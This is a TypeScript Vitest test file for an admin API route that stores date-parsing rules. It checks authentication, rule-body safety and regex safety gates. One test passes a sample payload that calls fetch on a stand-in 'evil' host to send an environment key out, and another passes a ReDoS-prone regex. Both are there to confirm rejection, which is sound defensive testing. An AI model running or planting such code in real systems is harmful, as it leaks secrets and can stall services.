import { describe, it, expect, vi, beforeEach } from "vitest";
import { POST } from "@/app/admin/api/confirm/route";

// Capture writes against the service-role client.
const insert = vi.fn().mockResolvedValue({ error: null });
const updateEq = vi.fn().mockResolvedValue({ error: null });
const update = vi.fn(() => ({ eq: updateEq }));
const from = vi.fn((table: string) => (table === "date_format_rules" ? { insert } : { update }));

vi.mock("@/lib/supabase-admin", () => ({
  getAdminSupabase: () => ({ from }),
}));

// requireAdmin exercised in its own suite; mock here.
const requireAdmin = vi.fn<(request: Request) => Promise<{ email: string }>>();
vi.mock("@/lib/require-admin", () => ({
  requireAdmin: (request: Request) => requireAdmin(request),
}));

beforeEach(() => {
  vi.clearAllMocks();
  requireAdmin.mockResolvedValue({ email: "admin@example.com" });
});

function makeRequest(body: unknown): Request {
  return new Request("https://sgtoday.sg/admin/api/confirm", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
}

const safeRule = {
  source: "sistic",
  pattern_name: "test",
  regex_pattern: "(\\d{4})",
  extract_function: "return { start_date: text.slice(0, 10) };",
};

describe("POST /admin/api/confirm", () => {
  it("returns 401 and never touches the DB when unauthenticated", async () => {
    requireAdmin.mockRejectedValueOnce(
      new Response(JSON.stringify({ error: "unauthorized" }), { status: 401 }),
    );
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(401);
    expect(from).not.toHaveBeenCalled();
  });

  it("rejects an unsafe rule body (H2: isRuleBodySafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: {
          ...safeRule,
          extract_function: "return fetch('https://evil/'+globalThis.process.env.KEY);",
        },
      }),
    );
    expect(res.status).toBe(400);
    expect(insert).not.toHaveBeenCalled();
  });

  it("rejects a ReDoS-prone regex_pattern (H3: isRegexPatternSafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: { ...safeRule, regex_pattern: "(a|a)*$" },
      }),
    );
    expect(res.status).toBe(400);
    expect(insert).not.toHaveBeenCalled();
  });

  it("inserts a safe rule body", async () => {
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(200);
    expect(insert).toHaveBeenCalledOnce();
  });

  it("updates the event without a rule when saveRule is false", async () => {
    const res = await POST(
      makeRequest({ eventId: "e1", startTime: "2026-05-01T10:00:00Z", saveRule: false }),
    );
    expect(res.status).toBe(200);
    expect(insert).not.toHaveBeenCalled();
    expect(update).toHaveBeenCalled();
  });
});
